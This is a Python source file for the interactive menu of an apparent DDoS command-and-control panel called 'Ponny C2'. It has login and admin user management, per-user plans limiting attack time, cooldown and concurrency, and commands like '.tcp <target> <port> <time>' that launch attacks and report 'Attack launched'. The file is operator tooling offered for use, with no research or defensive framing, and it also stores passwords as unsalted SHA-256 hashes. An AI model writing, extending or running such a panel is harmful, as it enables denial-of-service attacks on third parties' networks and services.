"""
views/menu_view.py
Main interactive menu.

Flow:
  - Start: login phase (only login / help / exit)
  - With session: commands based on role
  - Dot-syntax: .method target [port] [time]
  - After each command: pause + clear + mini-header
"""

import sys
from prompt_toolkit import prompt
from prompt_toolkit.key_binding import KeyBindings
from prompt_toolkit.keys import Keys
from prompt_toolkit.history import InMemoryHistory

from views.console_view import (
    print_banner, print_separator, print_separator_thin,
    print_mini_header, pause_and_clear, clear_screen,
    print_ok, print_error, print_info, ask, ask_password
)
from services.user_service import UserService
from services.log_service import LogService
from services.method_service import MethodService
from services.attack_service import AttackService
from repositories.ongoing_repository import OngoingRepository


HELP_NO_LOGIN = [
    ("login",                        "Login"),
    ("help",                         "Show this help"),
    ("exit",                         "Exit"),
]

HELP_USER = [
    ("methods",                      "List available methods"),
    ("ongoing",                      "View own ongoing actions"),
    ("logs",                         "View own log history"),
    (".method target [port] [time]", "Execute method  eg: .tcp 10.0.0.1 80 30"),
    ("clear / cls",                  "Clear screen"),
    ("logout",                       "Logout"),
    ("help",                         "Show this help"),
    ("exit",                         "Exit"),
]

HELP_ADMIN = [
    ("register",                     "Register new user"),
    ("users",                        "List registered users"),
    ("plan [--user <id>]",           "View plan (admin can view others)"),
    ("edit <id> [key val...]",       "Edit user (max_time, cooldown, max_conn, active, username, password)"),
    ("delete <id>",                  "Delete user"),
    ("methods",                      "List available methods"),
    ("ongoing",                      "View all ongoing actions"),
    ("logs",                         "View all logs"),
    (".method target [port] [time]", "Execute method  eg: .tcp 10.0.0.1 80 30"),
    ("clear / cls",                  "Clear screen"),
    ("logout",                       "Logout"),
    ("help",                         "Show this help"),
    ("exit",                         "Exit"),
]


class MenuView:
    def __init__(self):
        self._users = UserService()
        self._logs = LogService()
        self._method_service = MethodService()
        self._attack_service = AttackService(self._method_service)
        self._ongoing_repo = OngoingRepository()
        self._history = InMemoryHistory()
        self._current_user = None

    def run(self):
        clear_screen()
        print_banner()
        while True:
            self._login_phase()
            if self._current_user:
                clear_screen()
                print_banner()
                self._menu_phase()
            # After logout, returns to login_phase

    def _create_prompt_bindings(self):
        bindings = KeyBindings()
        return bindings

    # ------------------------------------------------------------------ #
    #  Phases
    # ------------------------------------------------------------------ #

    def _login_phase(self):
        """Accepts only login / help / exit until the user logs in."""
        print_info("Log in to access the CNC.")

        bindings = self._create_prompt_bindings()

        while not self._current_user:
            try:
                cmd = prompt(
                    "\n  cnc> ",
                    history=None,
                    auto_suggest=None,
                    enable_history_search=False,
                    vi_mode=False,
                    key_bindings=bindings,
                ).strip().lower()

                if cmd == "":
                    continue

                elif cmd == "exit":
                    print_info("Closing tool...")
                    sys.exit(0)

                elif cmd == "login":
                    self._login()

                elif cmd == "help":
                    self._show_help()

                else:
                    print_error(
                        "You must log in first. Use 'login'."
                    )

            except KeyboardInterrupt:
                print()
                print_info(
                    "Interruption detected. Type 'exit' to quit."
                )

            except EOFError:
                print()
                print_info("Input closed. Type 'exit' to quit.")

    def _menu_phase(self):
        """Main loop with protected prompt and no history."""
        bindings = self._create_prompt_bindings()

        while self._current_user:
            try:
                raw = prompt(
                    f"\n  [{self._current_user.username}]> ",
                    history=self._history,
                    auto_suggest=None,
                    enable_history_search=False,
                    vi_mode=False,
                    key_bindings=bindings,
                ).strip()

                if raw.startswith((" ", "\t")):
                    print_error(
                        "Invalid command: must not start with space or tab."
                    )
                    pause_and_clear()
                    continue

                cmd = raw.lower()

                if not cmd:
                    continue

                informative_commands = {"help", "methods", "ongoing", "logs", "users", "register"}
                
                # Limpiar pantalla ANTES si es un comando informativo
                if cmd in informative_commands:
                    clear_screen()
                    print_mini_header()

                if cmd == "help":
                    self._show_help()

                elif cmd == "exit":
                    print_info("Closing tool...")
                    sys.exit(0)

                elif cmd == "logout":
                    self._logout()

                elif cmd in ("clear", "cls"):
                    clear_screen()
                    print_mini_header()

                elif cmd == "methods":
                    self._list_methods()

                elif cmd == "ongoing":
                    self._show_ongoing()

                elif cmd == "logs":
                    self._show_logs()

                elif cmd == "users":
                    self._require_admin(self._users_list)

                elif cmd == "register":
                    self._require_admin(self._register)

                elif cmd.startswith("plan"):
                    self._plan_cmd(raw)

                elif cmd.startswith("edit"):
                    self._require_admin(lambda: self._edit_cmd(raw))

                elif cmd.startswith("delete"):
                    self._require_admin(lambda: self._delete_cmd(raw))

                elif cmd.startswith("."):
                    self._run_method_command(raw)

                else:
                    print_error(
                        f"Unknown command: '{cmd}'. Type 'help'."
                    )

            except KeyboardInterrupt:
                print()
                print_info(
                    "Interruption detected. Type 'exit' to quit."
                )

            except EOFError:
                print()
                print_info("Input closed. Type 'exit' to quit.")

    # ------------------------------------------------------------------ #
    #  Access control
    # ------------------------------------------------------------------ #

    def _require_admin(self, handler):
        if not self._current_user.is_admin():
            print_error("You do not have permission to use this command.")
            return
        handler()

    # ------------------------------------------------------------------ #
    #  Auth
    # ------------------------------------------------------------------ #

    def _login(self):
        username = ask("Username")
        password = ask_password("Password")
        user = self._users.login(username, password)
        if not user:
            print_error("Incorrect credentials.")
            return
        self._current_user = user
        print_ok(f"Session started as '{user.username}' [{user.role}].")

    def _logout(self):
        print_info(f"Session closed: {self._current_user.username}")
        self._current_user = None

    def _register(self):
        """Registration of a new user — admin only."""
        print_separator()
        print("  REGISTER NEW USER")
        print_separator_thin()
        username = ask("Username")
        if not username:
            print_error("The username cannot be empty.")
            return
        password = ask_password("Password")
        if not password:
            print_error("The password cannot be empty.")
            return
        try:
            user = self._users.register(username, password)
            print_ok(f"User '{user.username}' created with role '{user.role}'.")
        except ValueError as e:
            print_error(str(e))

    # ------------------------------------------------------------------ #
    #  Display handlers
    # ------------------------------------------------------------------ #

    def _show_help(self):
        if not self._current_user:
            entries = HELP_NO_LOGIN
        elif self._current_user.is_admin():
            entries = HELP_ADMIN
        else:
            entries = HELP_USER

        print_separator()
        print("  HELP — Ponny C2")
        print_separator_thin()
        print(f"  {'COMMAND':<35} DESCRIPTION")
        print_separator_thin()
        for name, desc in entries:
            print(f"  {name:<35} {desc}")
        print_separator()

    def _list_methods(self):
        methods = self._method_service.list_methods()
        print_separator()
        print("  AVAILABLE METHODS")
        print_separator_thin()
        if not methods:
            print_info("No methods loaded in methods.json.")
            print_separator()
            return
            
        from collections import defaultdict
        grouped = defaultdict(list)
        for m in methods:
            api_group = m.api_env_url.replace("_URL", "") if m.api_env_url else "LOCAL"
            grouped[api_group].append(m)
            
        box_width = 76
        for api_name, meths in grouped.items():
            title = f" [ {api_name} ] "
            top_line = "  ┌─" + title + "─" * (box_width - len(title) - 3) + "┐"
            print(top_line)
            for m in meths:
                desc = m.description[:53] if m.description else ""
                print(f"  │ {m.name_method:<18} {desc:<53} │")
            bottom_line = "  └" + "─" * (box_width - 2) + "┘"
            print(bottom_line)
            
        print_separator()

    def _run_method_command(self, raw: str):
        """Parses and executes: .method target [port] [time]"""
        parts = raw[1:].split()

        if not parts:
            print_error("Syntax: .method target [port] [time]")
            return

        name_method = parts[0].lower()

        if len(parts) < 2:
            print_error(f"Missing target. Example: .{name_method} 192.168.1.10")
            return

        target   = parts[1]
        port     = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else None
        time_val = int(parts[3]) if len(parts) > 3 and parts[3].isdigit() else None

        method = self._method_service.get_method(name_method)
        if not method:
            print_error("The entered method does not exist.")
            return

        credentials = None
        if method.type == "ssh":
            print_separator_thin()
            print_info("CNC credentials to authorize the SSH probe:")
            ssh_user = ask("Username")
            ssh_pass = ask_password("Password")
            authorized = self._users.login(ssh_user, ssh_pass)
            if not authorized:
                print_error("SSH user not authorized in the DB.")
                return
            credentials = {"username": ssh_user, "password": ssh_pass}

        attack, error_msg = self._attack_service.create(
            name_method=name_method,
            target=target,
            port=port,
            time=time_val,
            user_id=self._current_user.id,
            credentials=credentials
        )

        if attack:
            output = {
                "message": "Attack launched",
                "method": attack.name_method,
                "target": attack.target,
                "port": attack.port,
                "time": attack.time,
                "status": attack.status
            }
            print_separator()
            print_ok(
                f"{output['message']}: {output['method']} {output['target']} {output['port']} {output['time']}s")
            print_separator()
        else:
            print_separator()
            print_error(f"Error to send attack: {error_msg}")
            print_separator()

    def _show_ongoing(self):
        import datetime
        all_ongs = self._ongoing_repo.find_visible_for_user(self._current_user)
        
        ongs = []
        now = datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)
        for o in all_ongs:
            if not o.created_at:
                continue
            try:
                created = datetime.datetime.strptime(o.created_at, "%Y-%m-%d %H:%M:%S")
                expires = created + datetime.timedelta(seconds=o.time)
                if now < expires:
                    ongs.append(o)
            except Exception:
                pass

        print_separator()
        print("  ONGOING ACTIONS")
        print_separator_thin()
        if not ongs:
            print_info("No active ongoing actions.")
            print_separator()
            return
        print(f"  {'ID':<5} {'METHOD':<8} {'TARGET':<22} {'PORT':<6} {'TIME':<6} {'LAYER':<6} STATUS")
        print_separator_thin()
        for o in ongs:
            display_status = "RUNNING"
            print(
                f"  {o.id:<5} {o.name_method:<8} {o.target:<22} "
                f"{o.port:<6} {o.time:<6} {o.layer:<6} {display_status}"
            )
        print_separator()

    def _show_logs(self):
        logs = self._logs.get_logs(self._current_user)
        print_separator()
        print("  LOG HISTORY")
        print_separator_thin()
        if not logs:
            print_info("No records.")
            print_separator()
            return
        print(f"  {'STATUS':<12} {'ACTION':<18} {'TARGET':<20} MESSAGE")
        print_separator_thin()
        for log in logs:
            print(
                f"  [{log.status.upper():<10}] {log.action:<18} "
                f"{log.target:<20} {log.message[:38]}"
            )
        print_separator()

    def _users_list(self):
        users = self._users.list_users()
        print_separator()
        print("  REGISTERED USERS")
        print_separator_thin()
        if not users:
            print_info("No registered users.")
            print_separator()
            return
        print(f"  {'ID':<5} {'USERNAME':<20} {'ROLE':<10} CREATED")
        print_separator_thin()
        for u in users:
            print(f"  {u.id:<5} {u.username:<20} {u.role:<10} {u.created_at or ''}")
        print_separator()

    def _plan_cmd(self, raw: str):
        parts = raw.split()
        target_user = self._current_user
        if "--user" in parts:
            if not self._current_user.is_admin():
                print_error("Only admins can view other users' plans.")
                return
            idx = parts.index("--user")
            if idx + 1 < len(parts):
                user_id_str = parts[idx + 1]
                if user_id_str.isdigit():
                    u = self._users.get_user(int(user_id_str))
                    if u:
                        target_user = u
                    else:
                        print_error("User not found.")
                        return
                else:
                    print_error("User ID must be an integer.")
                    return
            else:
                print_error("Missing user ID after --user.")
                return

        print_separator()
        print(f"  PLAN FOR USER: {target_user.username} (ID: {target_user.id})")
        print_separator_thin()
        print(f"  Max Time: {target_user.max_time}s")
        print(f"  Cooldown: {target_user.cooldown}s")
        print(f"  Max Concurrent: {target_user.max_conn}")
        print(f"  Active: {'Yes' if target_user.active else 'No'}")
        print_separator()

    def _edit_cmd(self, raw: str):
        parts = raw.split()
        if len(parts) < 4 or len(parts) % 2 != 0:
            print_error("Syntax: edit <id> <key> <val> [<key> <val> ...]")
            return
        
        user_id_str = parts[1]
        if not user_id_str.isdigit():
            print_error("User ID must be an integer.")
            return
        
        user_id = int(user_id_str)
        kwargs = {}
        for i in range(2, len(parts), 2):
            key = parts[i]
            val = parts[i+1]
            if key in ("max_time", "cooldown", "max_conn"):
                if not val.isdigit():
                    print_error(f"Value for {key} must be an integer.")
                    return
                kwargs[key] = int(val)
            elif key == "active":
                kwargs[key] = val.lower() in ("1", "true", "yes", "on")
            elif key == "username":
                kwargs["username"] = val
            elif key == "password":
                import hashlib
                kwargs["password_hash"] = hashlib.sha256(val.encode("utf-8")).hexdigest()
            else:
                print_error(f"Unknown plan key: {key}")
                return
        
        from repositories.user_repository import UserRepository
        repo = UserRepository()
        updated = repo.update_plan(user_id, **kwargs)
        if updated:
            print_ok(f"User {user_id} updated successfully.")
        else:
            print_error("Could not update user or user not found.")

    def _delete_cmd(self, raw: str):
        parts = raw.split()
        if len(parts) != 2:
            print_error("Syntax: delete <id>")
            return
        
        user_id_str = parts[1]
        if not user_id_str.isdigit():
            print_error("User ID must be an integer.")
            return
        
        user_id = int(user_id_str)
        if user_id == self._current_user.id:
            print_error("You cannot delete yourself.")
            return
            
        from repositories.user_repository import UserRepository
        repo = UserRepository()
        deleted = repo.delete_user(user_id)
        if deleted:
            print_ok(f"User {user_id} deleted successfully.")
        else:
            print_error("Could not delete user or user not found.")